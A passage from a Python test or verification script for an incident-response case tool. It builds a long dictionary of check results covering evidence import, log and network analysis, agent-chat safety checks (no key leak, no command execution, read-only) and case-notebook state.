            "yara_x_source_only_pack_absent": yara_x_source_only_pack_absent,
            "agent_runtime_sidecar_present": agent_runtime_info[
                "agent_runtime_sidecar_present"
            ],
            "agent_runtime_component_manifest_valid": agent_runtime_info[
                "agent_runtime_component_manifest_valid"
            ],
            "agent_runtime_source_commit_matches": agent_runtime_info[
                "agent_runtime_source_commit_matches"
            ],
            "agent_runtime_license_bundle_present": agent_runtime_info[
                "agent_runtime_license_bundle_present"
            ],
            "health_status": health_status,
            "root_status": root_status,
            "root_content_type": root_type,
            "root_has_html": b"<html" in root_body[:500].lower(),
            "settings_status": settings_status,
            "settings_traceusb_home": settings["traceusb_home_abs"],
            "settings_home_matches": settings_home_matches,
            "settings_cases_root": settings["cases_root_abs"],
            "settings_cases_root_matches": settings_cases_root_matches,
            "settings_active_case_id": active_case_settings["active_case_id"],
            "settings_available_cases_count": len(active_case_settings["available_cases"]),
            "active_case_status": active_case_status,
            "active_case_readback_status": active_case_readback_status,
            "active_case_readback_persisted": active_case_readback_persisted,
            "active_case_persisted": active_case_persisted,
            "runtime_settings_file_exists": runtime_settings_file_exists,
            "runtime_settings_file_matches": runtime_settings_file_matches,
            "case_create_conflict_status": case_create_conflict_status,
            "case_create_conflict_safe": case_create_conflict_safe,
            "case_bootstrap_pending_status": case_bootstrap_pending_status,
            "case_bootstrap_pending_valid": case_bootstrap_pending_valid,
            "case_bootstrap_complete_status": case_bootstrap_complete_status,
            "case_bootstrap_complete_valid": case_bootstrap_complete_valid,
            "case_bootstrap_replay_status": case_bootstrap_replay_status,
            "case_bootstrap_replay_exact": case_bootstrap_replay_exact,
            "case_bootstrap_readback_status": case_bootstrap_readback_status,
            "case_bootstrap_readback_valid": case_bootstrap_readback_valid,
            "case_bootstrap_no_secret_leak": case_bootstrap_no_secret_leak,
            "settings_minimax_configured": settings["minimax"]["configured"],
            "readiness_status": readiness_status,
            "readiness_overall_status_present": readiness_overall_status_present,
            "readiness_runtime_kind_present": readiness_runtime_kind_present,
            "readiness_runtime_is_embedded": readiness_runtime_is_embedded,
            "readiness_manifest_status_present": readiness_manifest_status_present,
            "readiness_manifest_verified": readiness_manifest_verified,
            "readiness_traceusb_home_present": readiness_traceusb_home_present,
            "readiness_cases_root_present": readiness_cases_root_present,
            "readiness_minimax_configured_bool_only": readiness_minimax_configured_bool_only,
            "readiness_port_health_present": readiness_port_health_present,
            "readiness_operator_guidance_present": readiness_operator_guidance_present,
            "readiness_operator_guidance_has_handoff": readiness_operator_guidance_has_handoff,
            "readiness_operator_guidance_no_key_leak": readiness_operator_guidance_no_key_leak,
            "readiness_no_key_leak": readiness_no_key_leak,
            "readiness_no_side_effect": readiness_no_side_effect,
            "readiness_tshark_protocol_contract_valid": readiness_tshark_protocol_contract_valid,
            "readiness_tshark_protocol_source_only_missing": readiness_tshark_protocol_source_only_missing,
            "readiness_tshark_protocol_sanitized": readiness_tshark_protocol_sanitized,
            "readiness_registry_hive_contract_valid": readiness_registry_hive_contract_valid,
            "readiness_registry_hive_source_only_missing": readiness_registry_hive_source_only_missing,
            "readiness_registry_hive_sanitized": readiness_registry_hive_sanitized,
            "readiness_yara_x_contract_valid": readiness_yara_x_contract_valid,
            "readiness_yara_x_source_only_missing": readiness_yara_x_source_only_missing,
            "readiness_yara_x_sanitized": readiness_yara_x_sanitized,
            "evidence_search_status": evidence_search_status,
            "evidence_search_repeat_status": evidence_search_repeat_status,
            "evidence_search_metadata_status": evidence_search_metadata_status,
            "evidence_search_match_count": evidence_search["total_matched_evidence"],
            "evidence_search_has_raw_firewall_snippet": len(
                evidence_search_raw_matches
            )
            > 0,
            "evidence_search_metadata_has_match": evidence_search_metadata_has_match,
            "evidence_search_key_counts_stable": evidence_search_key_counts_stable,
            "evidence_search_skipped_field_present": "evidence_skipped"
            in evidence_search["scan_summary"],
            "evidence_search_truncated_field_present": "truncated"
            in evidence_search,
            "evidence_pack_retrieve_status": evidence_pack_retrieve_status,
            "evidence_pack_repeat_status": evidence_pack_repeat_status,
            "evidence_pack_secret_status": evidence_pack_secret_status,
            "evidence_pack_has_evidence_ref": evidence_pack_has_evidence_ref,
            "evidence_pack_bounded": evidence_pack_bounded,
            "evidence_pack_no_credential_leak": evidence_pack_no_credential_leak,
            "evidence_pack_advisory_not_confirmed": evidence_pack_advisory_not_confirmed,
            "evidence_pack_deterministic": evidence_pack_deterministic,
            "evidence_pack_no_side_effect": evidence_pack_no_side_effect,
            "evidence_pack_ai_recommendations_injected": evidence_pack_ai_recommendations_injected,
            "evidence_pack_direct_command_injected": evidence_pack_direct_command_injected,
            "scenario_status": scenario_status,
            "scenario_evidence_count": len(scenario["evidence"]),
            "scenario_task_count": len(scenario["tasks"]),
            "scenario_waiting_customer_count": waiting_customer,
            "scenario_graph_nodes": len(scenario["graph"]["nodes"]),
            "scenario_graph_edges": len(scenario["graph"]["edges"]),
            "scenario_progress_note_has_next": "下一步建议" in scenario["progress_note"],
            "scenario_detail_status": scenario_detail_status,
            "scenario_detail_has_topology": scenario_detail.get("has_topology"),
            "scenario_detail_has_golden": scenario_detail.get("has_golden_assertions"),
            "scenario_detail_expected_ambiguous_blocker": scenario_detail_expected_ambiguous_blocker,
            "scenario_verify_status": scenario_verify_status,
            "scenario_verify_result": scenario_verify.get("status"),
            "scenario_verify_match_count": scenario_verify.get("nat_preview_match_count"),
            "scenario_verify_blocker_committed": scenario_verify.get(
                "nat_commit_blocker_committed"
            ),
            "scenario_verify_no_confirmed_edge": scenario_verify.get(
                "no_confirmed_downstream_host_edge"
            ),
            "scenario_verify_cleanup_completed": scenario_verify.get(
                "cleanup_completed"
            ),
            "scenario_verify_no_active_case_pollution": scenario_verify_no_active_case_pollution,
            "trace003_scenario_detail_status": trace003_scenario_detail_status,
            "trace003_expected_complex_blocker": trace003_expected_complex_blocker,
            "trace003_verify_status": trace003_verify_status,
            "trace003_verify_result": trace003_verify.get("status"),
            "trace003_required_source_types_present": trace003_required_source_types_present,
            "trace003_nat_ambiguity_blocker": trace003_nat_ambiguity_blocker,
            "trace003_nat_no_confirmed_downstream_edge": trace003_nat_no_confirmed_downstream_edge,
            "trace003_web_hypothesis_not_confirmed": trace003_web_hypothesis_not_confirmed,
            "trace003_linux_hypothesis_not_confirmed": trace003_linux_hypothesis_not_confirmed,
            "trace003_web_event_in_timeline": trace003_web_event_in_timeline,
            "trace003_linux_event_in_timeline": trace003_linux_event_in_timeline,
            "trace003_no_confirmed_compromise": trace003_no_confirmed_compromise,
            "trace003_cleanup_completed": trace003_cleanup_completed,
            "trace003_no_active_case_pollution": trace003_no_active_case_pollution,
            "human_field_detail_status": human_field_detail_status,
            "human_field_expected_unresolved": human_field_expected_unresolved,
            "human_field_verify_status": human_field_verify_status,
            "human_field_verify_result": human_field_verify.get("status"),
            "human_field_golden_12_of_12": human_field_golden_12_of_12,
            "human_field_unresolved_attribution_terminal": human_field_verify.get(
                "unresolved_attribution_terminal"
            ),
            "human_field_no_confirmed_source_host": human_field_verify.get(
                "no_confirmed_source_host"
            ),
            "human_field_durable_reopen_can_continue": human_field_verify.get(
                "durable_reopen_can_continue"
            ),
            "human_field_review_final_boundary_passed": human_field_verify.get(
                "review_final_boundary_passed"
            ),
            "human_field_query_refinement_durable": human_field_verify.get(
                "query_refinement_durable"
            ),
            "human_field_cleanup_completed": human_field_verify.get(
                "cleanup_completed"
            ),
            "human_field_no_active_case_pollution": human_field_no_active_case_pollution,
            "human_field_no_llm_or_command": human_field_no_llm_or_command,
            "nat_trace_status": nat_trace_status,
            "nat_trace_match_count": len(nat_trace["matches"]),
            "nat_trace_has_downstream_host": "192.168.50.23" in nat_trace_hosts,
            "nat_trace_committed": nat_trace["committed"],
            "runtime_nat_trace_analyze_status": runtime_nat_trace_analyze_status,
            "runtime_nat_trace_analyze_match_count": runtime_nat_trace_analyze_match_count,
            "runtime_nat_trace_analyze_has_expected_host": runtime_nat_trace_analyze_has_expected_host,
            "runtime_nat_trace_analyze_no_raw_rows": runtime_nat_trace_analyze_no_raw_rows,
            "runtime_nat_trace_analyze_read_only": runtime_nat_trace_analyze_read_only,
            "runtime_triage_correlation_analyze_status": runtime_triage_correlation_analyze_status,
            "runtime_triage_correlation_analyze_match_count": runtime_triage_correlation_analyze_match_count,
            "runtime_triage_correlation_analyze_has_expected_process": runtime_triage_correlation_analyze_has_expected_process,
            "runtime_triage_correlation_analyze_no_raw_rows": runtime_triage_correlation_analyze_no_raw_rows,
            "runtime_triage_correlation_analyze_read_only": runtime_triage_correlation_analyze_read_only,
            "runtime_tool_boundary_exact_42": runtime_tool_boundary_exact_42,
            "runtime_pcap_analyze_status": runtime_pcap_analyze_status,
            "runtime_pcap_analyze_match_count": runtime_pcap_analyze_match_count,
            "runtime_pcap_analyze_expected_hit": runtime_pcap_analyze_expected_hit,
            "runtime_pcap_analyze_coverage_no_hit": runtime_pcap_analyze_coverage_no_hit,
            "runtime_pcap_analyze_no_raw_payload": runtime_pcap_analyze_no_raw_payload,
            "runtime_pcap_analyze_read_only": runtime_pcap_analyze_read_only,
            "runtime_pcap_protocol_analyze_status": runtime_pcap_protocol_analyze_status,
            "runtime_pcap_protocol_pack_missing_blocked": runtime_pcap_protocol_pack_missing_blocked,
            "runtime_pcap_protocol_missing_not_zero_hit": runtime_pcap_protocol_missing_not_zero_hit,
            "runtime_pcap_protocol_missing_advisory_no_fact": runtime_pcap_protocol_missing_advisory_no_fact,
            "runtime_pcap_protocol_missing_no_raw": runtime_pcap_protocol_missing_no_raw,
            "runtime_pcap_protocol_missing_side_effect_contract": runtime_pcap_protocol_missing_side_effect_contract,
            "runtime_dns_log_analyze_status": runtime_dns_log_analyze_status,
            "runtime_dns_log_analyze_parsed_count": runtime_dns_log_analyze_parsed_count,
            "runtime_dns_log_analyze_hint_matches": runtime_dns_log_analyze_hint_matches,
            "runtime_dns_log_analyze_nxdomain": runtime_dns_log_analyze_nxdomain,
            "runtime_dns_log_analyze_coverage_complete": runtime_dns_log_analyze_coverage_complete,
            "runtime_dns_log_analyze_no_raw": runtime_dns_log_analyze_no_raw,
            "runtime_dns_log_analyze_no_verdict": runtime_dns_log_analyze_no_verdict,
            "runtime_dns_log_analyze_read_only": runtime_dns_log_analyze_read_only,
            "runtime_file_sample_analyze_status": runtime_file_sample_analyze_status,
            "runtime_file_sample_analyze_hash_valid": runtime_file_sample_analyze_hash_valid,
            "runtime_file_sample_analyze_pe_valid": runtime_file_sample_analyze_pe_valid,
            "runtime_file_sample_analyze_linkage_valid": runtime_file_sample_analyze_linkage_valid,
            "runtime_file_sample_analyze_ioc_candidate": runtime_file_sample_analyze_ioc_candidate,
            "runtime_file_sample_analyze_no_raw_payload": runtime_file_sample_analyze_no_raw_payload,
            "runtime_file_sample_analyze_no_verdict": runtime_file_sample_analyze_no_verdict,
            "runtime_file_sample_analyze_read_only": runtime_file_sample_analyze_read_only,
            "runtime_safe_archive_import_binary_safe": runtime_safe_archive_import_binary_safe,
            "runtime_safe_archive_inventory_status": runtime_safe_archive_inventory_status,
            "runtime_safe_archive_inventory_expected_metadata": runtime_safe_archive_inventory_expected_metadata,
            "runtime_safe_archive_inventory_local_headers_valid": runtime_safe_archive_inventory_local_headers_valid,
            "runtime_safe_archive_inventory_blocked": runtime_safe_archive_inventory_blocked,
            "runtime_safe_archive_inventory_no_raw_member": runtime_safe_archive_inventory_no_raw_member,
            "runtime_safe_archive_inventory_no_verdict": runtime_safe_archive_inventory_no_verdict,
            "runtime_safe_archive_inventory_read_only": runtime_safe_archive_inventory_read_only,
            "runtime_web_log_analyze_status": runtime_web_log_analyze_status,
            "runtime_web_log_analyze_suspicious_uri": runtime_web_log_analyze_suspicious_uri,
            "runtime_web_log_analyze_auth_burst": runtime_web_log_analyze_auth_burst,
            "runtime_web_log_analyze_correlation": runtime_web_log_analyze_correlation,
            "runtime_web_log_analyze_has_evidence_anchors": runtime_web_log_analyze_has_evidence_anchors,
            "runtime_web_log_analyze_no_raw_events": runtime_web_log_analyze_no_raw_events,
            "runtime_web_log_analyze_read_only": runtime_web_log_analyze_read_only,
            "runtime_linux_triage_analyze_status": runtime_linux_triage_analyze_status,
            "runtime_linux_triage_analyze_process": runtime_linux_triage_analyze_process,
            "runtime_linux_triage_analyze_network": runtime_linux_triage_analyze_network,
            "runtime_linux_triage_analyze_persistence": runtime_linux_triage_analyze_persistence,
            "runtime_linux_triage_analyze_auth_burst": runtime_linux_triage_analyze_auth_burst,
            "runtime_linux_triage_analyze_hypothesis": runtime_linux_triage_analyze_hypothesis,
            "runtime_linux_triage_analyze_has_evidence_anchors": runtime_linux_triage_analyze_has_evidence_anchors,
            "runtime_linux_triage_analyze_no_raw_observations": runtime_linux_triage_analyze_no_raw_observations,
            "runtime_linux_triage_analyze_read_only": runtime_linux_triage_analyze_read_only,
            "runtime_persistence_analyze_status": runtime_persistence_analyze_status,
            "runtime_persistence_analyze_ioc_match": runtime_persistence_analyze_ioc_match,
            "runtime_persistence_analyze_process_match": runtime_persistence_analyze_process_match,
            "runtime_persistence_analyze_hypothesis": runtime_persistence_analyze_hypothesis,
            "runtime_persistence_analyze_has_evidence_anchors": runtime_persistence_analyze_has_evidence_anchors,
            "runtime_persistence_analyze_no_raw_records": runtime_persistence_analyze_no_raw_records,
            "runtime_persistence_analyze_graph_not_authority": runtime_persistence_analyze_graph_not_authority,
            "runtime_persistence_analyze_command_outputs_not_consumed": runtime_persistence_analyze_command_outputs_not_consumed,
            "runtime_persistence_analyze_read_only": runtime_persistence_analyze_read_only,
            "runtime_windows_event_analyze_status": runtime_windows_event_analyze_status,
            "runtime_windows_event_analyze_query_match": runtime_windows_event_analyze_query_match,
            "runtime_windows_event_analyze_auth_failure": runtime_windows_event_analyze_auth_failure,
            "runtime_windows_event_analyze_process_creation": runtime_windows_event_analyze_process_creation,
            "runtime_windows_event_analyze_structured_authentication": runtime_windows_event_analyze_structured_authentication,
            "runtime_windows_event_authentication_status_semantics": runtime_windows_event_authentication_status_semantics,
            "runtime_windows_event_failure_then_success_v5": runtime_windows_event_failure_then_success_v5,
            "runtime_windows_event_analyze_has_evidence_anchors": runtime_windows_event_analyze_has_evidence_anchors,
            "runtime_windows_event_analyze_no_raw_events": runtime_windows_event_analyze_no_raw_events,
            "runtime_windows_event_analyze_message_not_parsed": runtime_windows_event_analyze_message_not_parsed,
            "runtime_windows_event_analyze_no_authentication_material": runtime_windows_event_analyze_no_authentication_material,
            "runtime_windows_event_analyze_native_evtx_not_consumed": runtime_windows_event_analyze_native_evtx_not_consumed,
            "runtime_windows_event_analyze_derived_not_authority": runtime_windows_event_analyze_derived_not_authority,
            "runtime_windows_event_analyze_read_only": runtime_windows_event_analyze_read_only,
            "log_import_status": log_import_status,
            "log_import_evidence_id": log_import["evidence_id"],
            "log_import_sha256_len": len(log_import["sha256"]),
            "log_import_raw_preview_format": log_import["raw_preview"].get("format"),
            "log_import_ioc_ipv4_count": len(log_import["ioc_summary"].get("ipv4", [])),
            "log_import_stored_rel_path": log_import["stored_rel_path"],
            "upload_import_status": upload_import_status,
            "upload_evidence_id_present": upload_evidence_id_present,
            "upload_sha256_len": upload_sha256_len,
            "upload_stored_rel_under_cases": upload_stored_rel_under_cases,
            "upload_source_rel_under_imports": upload_source_rel_under_imports,
            "upload_ioc_summary_present": upload_ioc_summary_present,
            "upload_raw_preview_present": upload_raw_preview_present,
            "upload_audit_present": upload_audit_present,
            "bundle_import_status": bundle_import_status,
            "bundle_imported_count": len(bundle_import["imported"]),
            "bundle_skipped_count": len(bundle_import["skipped"]),
            "bundle_manifest_exists": bundle_manifest_exists,
            "bundle_manifest_rel_under_imports": bundle_manifest_rel_under_imports,
            "bundle_evidence_ids_present": bundle_evidence_ids_present,
            "bundle_evidence_under_case": bundle_evidence_under_case,
            "bundle_audit_present": bundle_audit_present,
            "bundle_no_graph_task_side_effect": bundle_no_graph_task_side_effect,
            "mapping_import_status": mapping_import_status,
            "mapping_schema_status": mapping_schema_status,
            "mapping_schema_version": mapping_schema.get("canonical_schema_version", ""),
            "mapping_schema_has_firewall_log": "firewall_log"
            in mapping_schema.get("source_types", {}),
            "mapping_suggest_status": mapping_suggest_status,
            "mapping_suggest_has_source_type": mapping_suggest_has_source_type,
            "mapping_suggest_confidence_present": mapping_suggest_confidence_present,
            "mapping_suggest_column_map_present": mapping_suggest_column_map_present,
            "mapping_suggest_no_side_effect": mapping_suggest_no_side_effect,
            "mapping_suggest_non_vendor_warning": mapping_suggest_non_vendor_warning,
            "mapping_suggest_preview_apply_gate": mapping_suggest_preview_apply_gate,
            "builtin_mapping_template_status": builtin_mapping_template_status,
            "builtin_mapping_template_count": builtin_mapping_template_count,
            "builtin_mapping_template_has_firewall_generic": builtin_mapping_template_has_firewall_generic,
            "builtin_mapping_template_labeled_generic": builtin_mapping_template_labeled_generic,
            "builtin_mapping_template_verified_vendor_false": builtin_mapping_template_verified_vendor_false,
            "builtin_mapping_template_has_sample_basis": builtin_mapping_template_has_sample_basis,
            "builtin_mapping_template_prefill_preview_status": builtin_mapping_template_prefill_preview_status,
            "builtin_mapping_template_prefill_requires_manual_apply": builtin_mapping_template_prefill_requires_manual_apply,
            "mapping_preview_status": mapping_preview_status,
            "mapping_preview_missing_required_empty": mapping_preview["missing_required_fields"] == [],
            "mapping_apply_status": mapping_apply_status,
            "mapping_wizard_import_status": mapping_wizard_import_status,
            "mapping_wizard_transform_preview_status": mapping_wizard_transform_preview_status,
            "mapping_wizard_regex_extract_works": mapping_wizard_regex_extract_works,
            "mapping_wizard_split_part_works": mapping_wizard_split_part_works,
            "mapping_wizard_merge_works": mapping_wizard_merge_works,
            "mapping_wizard_value_map_works": mapping_wizard_value_map_works,
            "mapping_wizard_transform_preview_present": mapping_wizard_transform_preview_present,
            "mapping_wizard_transform_warnings_present": mapping_wizard_transform_warnings_present,
            "mapping_wizard_apply_status": mapping_wizard_apply_status,
            "mapping_wizard_transforms_in_profile": mapping_wizard_transforms_in_profile,
            "mapping_wizard_transforms_in_audit": mapping_wizard_transforms_in_audit,
            "mapping_wizard_normalized_source_lineage": mapping_wizard_normalized_source_lineage,
            "mapping_wizard_not_vendor_certified": mapping_wizard_not_vendor_certified,
            "mapping_wizard_no_graph_task_command_side_effect": mapping_wizard_no_graph_task_command_side_effect,
            "mapping_template_save_status": mapping_template_save_status,
            "mapping_template_list_status": mapping_template_list_status,
            "mapping_template_list_has_saved": mapping_template_list_has_saved,
            "mapping_template_get_status": mapping_template_get_status,
            "mapping_template_has_no_source_evidence": mapping_template_has_no_source_evidence,
            "mapping_template_audit_present": mapping_template_audit_present,
            "mapping_normalized_artifact_exists": mapping_normalized_artifact_exists,
            "mapping_normalized_rel_under_derived": mapping_normalized_rel_under_derived,
            "mapping_profile_artifact_exists": mapping_profile_artifact_exists,
            "mapping_profile_rel_under_config": mapping_profile_rel_under_config,
            "mapping_normalized_has_source_lineage": mapping_normalized_has_source_lineage,
            "nat_trace_after_import_status": nat_trace_after_import_status,
            "nat_trace_after_import_has_downstream_host": "192.168.50.23"
            in nat_trace_after_import_hosts,
            "nat_trace_mapped_status": nat_trace_mapped_status,
            "nat_trace_on_mapped_log_matches_expected": nat_trace_on_mapped_log_matches_expected,
            "mapping_audit_present": mapping_audit_present,
            "mapping_does_not_create_evidence_record": mapping_does_not_create_evidence_record,
            "event_import_status": event_import_status,
            "event_parse_status": event_parse_status,
            "event_parse_event_count": event_parse.get("event_count", 0),
            "event_parse_skipped_count": event_parse.get("skipped_count", 0),
            "event_parse_artifact_exists": event_parse_artifact_exists,
            "timeline_has_event_level_entry": bool(timeline_event_level_entries),
            "timeline_event_time_distinct_from_record_time": timeline_event_time_distinct_from_record_time,
            "event_entry_has_evidence_id": event_entry_has_evidence_id,
            "timeline_event_level_count_stable": len(timeline_event_level_entries)
            == len(timeline_repeat_event_level_entries),
            "evtx_fixture_status": evtx_fixture_status,
            "evtx_import_status": evtx_import_status,
            "evtx_parse_status": evtx_parse_status,
            "evtx_parse_result_status": evtx_parse.get("status", ""),
            "evtx_conversion_status": evtx_conversion_payload.get("status", ""),
            "evtx_converted_artifact_exists": evtx_converted_artifact_exists,
            "evtx_parse_artifact_exists": evtx_parse_artifact_exists,
            "evtx_timeline_has_event_level_entry": evtx_timeline_has_event_level_entry,
            "evtx_event_has_evidence_id": evtx_event_has_evidence_id,
            "recommendations_status": recommendations_status,
            "recommendations_result_status": recommendations["status"],
            "recommendations_confirmed_facts_count": len(recommendations["confirmed_facts"]),
            "recommendations_json_rel_path": recommendations["json_rel_path"],
            "recommendations_markdown_rel_path": recommendations["markdown_rel_path"],
            "recommendations_json_exists": recommendations_json_exists,
            "recommendations_markdown_exists": recommendations_markdown_exists,
            "recommendations_abs_paths_under_cases": recommendations_abs_paths_under_cases,
            "recommendations_abs_paths_under_home": recommendations_abs_paths_under_home,
            "recommendations_rel_paths_under_cases": recommendations_rel_paths_under_cases,
            "recommendations_evidence_refs": len(recommendations["evidence_refs"]),
            "recommendations_has_fake_judgment": recommendations_has_fake_judgment,
            "recommendations_has_fake_command": recommendations_has_fake_command,
            "recommendations_has_expected_evidence_ref": recommendations_has_expected_evidence_ref,
            "recommendations_has_invalid_json_warning": recommendations_has_invalid_json_warning,
            "task_create_status": task_create_status,
            "task_create_id": created_task["task_id"],
            "task_transition_status": task_transition_status,
            "task_transition_result_status": task_transition["task"]["status"],
            "task_transition_blocker_reason": task_transition["task"]["blocker_reason"],
            "progress_artifact_status": progress_artifact_status,
            "progress_artifact_rel_path": progress_artifact["rel_path"],
            "progress_artifact_exists": Path(progress_artifact["abs_path"]).is_file(),
            "agent_loop_status": loop_status,
            "agent_loop_result_status": loop_result["status"],
            "agent_loop_step_count": len(loop_result["steps"]),
            "agent_loop_run_command_count": len(loop_run_command_steps),
            "agent_loop_first_run_command_text": first_loop_run_command_text,
            "agent_loop_evidence_count": len(loop_result["evidence_ids"]),
            "agent_loop_progress_note_has_evidence": "EV-" in loop_result["progress_note"],
            "ai_context_packet_exists": bool(ai_context_packet),
            "ai_context_rel_under_cases": rel_path_under_case_subdir(
                home,
                args.case_id,
                ai_context_rel_path,
                "ai/context",
            ),
            "ai_context_sha256_len": len(str(ai_context_packet.get("sha256", ""))),
            "ai_context_audit_present": ai_context_audit_present,
            "ai_context_step_breakdown_present": bool(ai_context_steps),
            "ai_context_reason_advisory": ai_context_reason_advisory,
            "ai_context_list_status": ai_context_list_status,
            "ai_context_read_status": ai_context_read_status,
            "ai_context_list_has_context": ai_context_list_has_context,
            "ai_context_no_graph_task_side_effect": ai_context_no_graph_task_side_effect,
            "notebook_status": notebook_status,
            "mission_status": mission_status,
            "mission_contract_valid": mission_contract_valid,
            "mission_notebook_projection_consistent": mission_notebook_projection_consistent,
            "mission_no_side_effect_on_read": notebook_no_side_effect_on_read,
            "findings_status": findings_status,
            "findings_contract_valid": findings_contract_valid,
            "findings_current_case_only": findings.get("case_id") == args.case_id,
            "findings_read_only": findings_read_only,
            "response_guidance_status": response_guidance_status,
            "response_guidance_contract_valid": response_guidance_contract_valid,
            "response_guidance_items_advisory_not_executed": response_guidance_items_advisory_not_executed,
            "response_guidance_read_only": response_guidance_read_only,
            "response_guidance_no_raw_or_path_marker": response_guidance_no_raw_or_path_marker,
            "dossier_status": dossier_status,
            "dossier_contract_valid": dossier_contract_valid,
            "dossier_current_case_only": dossier.get("case_id") == args.case_id,
            "dossier_read_only": dossier_read_only,
            "dossier_claim_authority_consistent": dossier_claim_authority_consistent,
            "dossier_cancel_boundary": dossier_cancel_boundary,
            "dossier_handoff_readiness_3state": dossier_handoff_readiness_3state,
            "dossier_delivery_readiness_contract": dossier_delivery_readiness_contract,
            "dossier_delivery_no_raw_path_secret": dossier_delivery_no_raw_path_secret,
            "dossier_no_llm_or_command": dossier_no_llm_or_command,
            "notebook_has_status_summary": notebook_has_status_summary,
            "notebook_has_recent_ai_context": notebook_has_recent_ai_context,
            "notebook_has_next_tasks": notebook_has_next_tasks,
            "notebook_has_timeline_highlights": notebook_has_timeline_highlights,
            "notebook_workflow_guidance_present": notebook_workflow_guidance_present,
            "notebook_workflow_guidance_has_next_action": notebook_workflow_guidance_has_next_action,
            "notebook_workflow_guidance_advisory_not_confirmed": notebook_workflow_guidance_advisory_not_confirmed,
            "notebook_workflow_guidance_requires_explicit_action": notebook_workflow_guidance_requires_explicit_action,
            "notebook_operator_checklist_present": notebook_operator_checklist_present,
            "notebook_operator_checklist_has_manual_readiness": notebook_operator_checklist_has_manual_readiness,
            "notebook_operator_checklist_has_evidence_intake": notebook_operator_checklist_has_evidence_intake,
            "notebook_operator_checklist_has_navigation_hints": notebook_operator_checklist_has_navigation_hints,
            "notebook_operator_checklist_advisory_not_confirmed": notebook_operator_checklist_advisory_not_confirmed,
            "notebook_task_draft_requires_explicit_create": notebook_task_draft_requires_explicit_create,
            "notebook_advisory_not_confirmed": notebook_advisory_not_confirmed,
            "notebook_no_side_effect_on_read": notebook_no_side_effect_on_read,
            "agent_chat_status": agent_chat_status,
            "agent_chat_pre_commands_status": agent_chat_pre_commands_status,
            "agent_chat_async": agent_chat_runtime["async"],
            "agent_chat_run_id_present": bool(agent_chat_runtime["run_id"]),
            "agent_chat_poll_count": agent_chat_runtime["poll_count"],
            "agent_chat_terminal_status": agent_chat_runtime["terminal_status"],
            "agent_chat_terminal_artifact_sha256_valid": agent_chat_runtime["terminal_artifact_sha256_valid"],
            "agent_chat_runtime_switch_safe": agent_chat_runtime["runtime_switch_safe"],
            "agent_chat_runtime_contract_valid": agent_chat_runtime_contract_valid,
            "agent_chat_turn_id_present": agent_chat_turn_id_present,
            "agent_chat_plan_present": agent_chat_plan_present,
            "agent_chat_tool_call_count": agent_chat_tool_call_count,
            "agent_chat_scenario_load_called": agent_chat_scenario_load_called,
            "agent_chat_notebook_summary_called": agent_chat_notebook_summary_called,
            "agent_chat_evidence_refs_present": agent_chat_evidence_refs_present,
            "agent_chat_evidence_refs_contract_valid": (
                agent_chat_evidence_refs_contract_valid
            ),
            "agent_chat_artifact_refs_bounded": agent_chat_artifact_refs_bounded,
            "agent_chat_advisory_not_confirmed": agent_chat_advisory_not_confirmed,
            "agent_chat_graph_hypothesis_refs_valid": agent_chat_graph_hypothesis_refs_valid,
            "agent_chat_case_evidence_bundle_called": (
                agent_chat_case_evidence_bundle_called
            ),
            "agent_chat_case_evidence_bundle_artifacts_exact": (
                agent_chat_case_evidence_bundle_artifacts_exact
            ),
            "agent_chat_case_evidence_bundle_no_fact_side_effects": (
                agent_chat_case_evidence_bundle_no_fact_side_effects
            ),
            "agent_chat_case_evidence_bundle_contract_valid": (
                agent_chat_case_evidence_bundle_contract_valid
            ),
            "agent_chat_no_key_leak": agent_chat_no_key_leak,
            "agent_chat_no_command_execution": agent_chat_no_command_execution,
            "agent_chat_audit_present": agent_chat_audit_present,
            "agent_run_history_status": agent_run_history_status,
            "agent_run_history_schema_valid": agent_run_history_schema_valid,
            "agent_run_history_current_visible": agent_run_history_current_visible,
            "agent_run_history_terminal_result_available": (
                agent_run_history_terminal_result_available
            ),
            "agent_run_history_no_key_leak": agent_run_history_no_key_leak,
            "agent_run_history_no_side_effect": agent_run_history_no_side_effect,
            "staged_attachment_status": staged_attachment_status,
            "staged_attachment_list_status": staged_attachment_list_status,
            "staged_attachment_id_present": staged_attachment_id.startswith("ATT-"),
            "staged_attachment_api_contract_valid": staged_attachment_api_contract_valid,
            "request_pack_status": request_pack_status,
            "request_pack_md_exists": request_pack_md_exists,
            "request_pack_json_exists": request_pack_json_exists,
            "request_pack_has_blocker_item": request_pack_has_blocker_item,
            "request_pack_items_have_source_ref": request_pack_items_have_source_ref,
            "request_pack_audit_present": request_pack_audit_present,
            "request_pack_no_llm_call": request_pack_no_llm_call,
            "request_pack_advisory_not_confirmed": request_pack_advisory_not_confirmed,
            "request_pack_no_graph_task_side_effect": request_pack_no_graph_task_side_effect,
            "reply_import_status": reply_import_status,
            "reply_evidence_id_present": bool(reply_evidence_id),
            "blocker_link_status": blocker_link_status,
            "blocker_link_artifact_exists": blocker_link_artifact_exists,
            "blocker_link_audit_present": blocker_link_audit_present,
            "blocker_link_resume_hint_present": blocker_link_resume_hint_present,
            "blocker_recovery_resume_then_blocker_cleared": blocker_recovery_resume_then_blocker_cleared,
            "reply_not_auto_resumed": reply_not_auto_resumed,
            "reply_advisory_not_confirmed": reply_advisory_not_confirmed,
            "blocker_link_no_graph_command_side_effect": blocker_link_no_graph_command_side_effect,
            "web_log_import_status": web_log_import_status,
            "auth_log_import_status": auth_log_import_status,
            "web_log_analysis_preview_status": web_log_analysis_preview_status,
            "web_log_analysis_commit_status": web_log_analysis_commit_status,
            "web_log_suspicious_uri_flagged": web_log_suspicious_uri_flagged,
            "auth_failure_burst_flagged": auth_failure_burst_flagged,
            "web_auth_correlation_present": web_auth_correlation_present,
            "web_log_analysis_artifact_exists": web_log_analysis_artifact_exists,
            "web_log_analysis_audit_present": web_log_analysis_audit_present,
            "web_event_timeline_status": web_event_timeline_status,
            "web_event_in_timeline": web_event_in_timeline,
            "web_event_has_evidence_id": web_event_has_evidence_id,
            "web_log_no_confirmed_fact": web_log_no_confirmed_fact,
            "web_log_analysis_no_graph_task_command_side_effect": web_log_analysis_no_graph_task_command_side_effect,
            "linux_process_import_status": linux_process_import_status,
            "linux_network_import_status": linux_network_import_status,
            "linux_cron_import_status": linux_cron_import_status,
            "linux_systemd_import_status": linux_systemd_import_status,
            "linux_triage_preview_status": linux_triage_preview_status,
            "linux_triage_commit_status": linux_triage_commit_status,
            "linux_suspicious_process_flagged": linux_suspicious_process_flagged,
            "linux_suspicious_network_flagged": linux_suspicious_network_flagged,
            "linux_persistence_flagged": linux_persistence_flagged,
